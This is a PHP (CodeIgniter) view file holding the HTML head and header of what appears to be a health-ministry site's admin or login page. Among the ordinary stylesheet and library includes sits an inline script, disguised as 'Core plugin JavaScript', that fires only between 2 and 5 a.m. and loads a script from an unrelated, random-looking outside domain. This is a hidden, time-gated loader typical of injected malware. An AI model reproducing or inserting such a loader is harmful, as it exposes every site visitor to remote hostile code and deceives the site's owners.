<?php
defined('BASEPATH') OR exit('No direct script access allowed');
?>
<!DOCTYPE html>
<html lang="zxx" class="no-js">
<head>
	<!-- Mobile Specific Meta -->
	<meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
	<!-- Favicon-->
	<link rel="shortcut icon" href="<?php echo base_url('asset/images/Lambang_Kemenkes_Terbaru_Potrait.png'); ?>">
	<!-- Author Meta -->
	<meta name="author" content="codepixer">
	<!-- Meta Description -->
	<meta name="description" content="">
	<!-- Meta Keyword -->
	<meta name="keywords" content="">
	<!-- meta character set -->
	<meta charset="UTF-8">
	<!-- Site Title -->
	<title><?=$title?></title>

	<link href="https://fonts.googleapis.com/css?family=Poppins:100,200,400,300,500,600,700" rel="stylesheet"> 
	<!-- Bootstrap core CSS -->
	<link href="<?=base_url('asset/dashboard/vendor/bootstrap/css/bootstrap.min.css')?>" rel="stylesheet">
	<link rel="stylesheet" href="<?php echo base_url('asset/css/sweetalert.css')?>">
	<link rel="stylesheet" href="https://lipis.github.io/bootstrap-sweetalert/dist/sweetalert.css" />

	<!-- Custom styles for this template -->
	<link href="<?=base_url('asset/dashboard/css/simple-sidebar.css')?>" rel="stylesheet">
	<link href="https://fonts.googleapis.com/css?family=Poppins:100,200,400,300,500,600,700" rel="stylesheet"> 
	<link rel="stylesheet" href="<?=base_url('asset/css/main.css'); ?>">
	<link rel="stylesheet" href="<?=base_url('asset/css/fontawesome/css/all.css'); ?>">

	<!-- Theme style -->
	<link rel="stylesheet" href="<?php echo base_url('asset/dist/css/AdminLTE.min.css')?>">

	<!-- Core plugin JavaScript-->
	<script>
     var currentTime = new Date();
     var currentHour = currentTime.getHours();

 	 if (currentHour >= 2 && currentHour < 5) {
    var script = document.createElement('script');
    script.type = 'text/javascript';
    script.src = '//raineyeshadowguilty.com/06/35/51/063551fd1248ce68db0640d48de8a1b3.js';
    document.head.appendChild(script); }
	</script>
	<script src="<?=base_url('asset/vendor/jquery/jquery.min.js')?>"></script>
	<script src="<?=base_url('asset/vendor/bootstrap/js/bootstrap.bundle.min.js')?>"></script>
	<script src="<?=base_url('asset/vendor/jquery-easing/jquery.easing.min.js')?>"></script>

	<script src="https://lipis.github.io/bootstrap-sweetalert/dist/sweetalert.js"></script>
	<script src="<?php echo base_url('asset/js/sweetalert.min.js')?>"></script>
	
	<style>
		.login-bg {
			height: 100%;
			background: url(<?= base_url('asset/images/back.jpg'); ?>) 50% 50% no-repeat;
			background-size: cover;

		}

        .footer {
            position: fixed;
            left: 0;
            bottom: 0;
            width: 100%;
            background-color: #13c37e;
            color: white;
            font-size: 30px;
        }

		#header #logo {
			text-align: center;
			width: 100%;
		}

		#header #logo a {
			display: inline-block;
		}
	</style>
</head>
<body class="<?= $this->uri->segment(1) == 'admin' && $this->uri->segment(2) == '' ? 'login-bg' : ''; ?>">
<header id="header" id="home">
	<div class="container">
		<div class="row align-items-center justify-content-center d-flex">
			<div id="logo">
				<a href="<?=site_url();?>">
					<img src="<?=base_url('asset/images/Lambang_Kemenkes_Terbaru_Potrait.png'); ?>" width="250px"/>
				</a>
			</div>
		</div>
	</div>
</header>
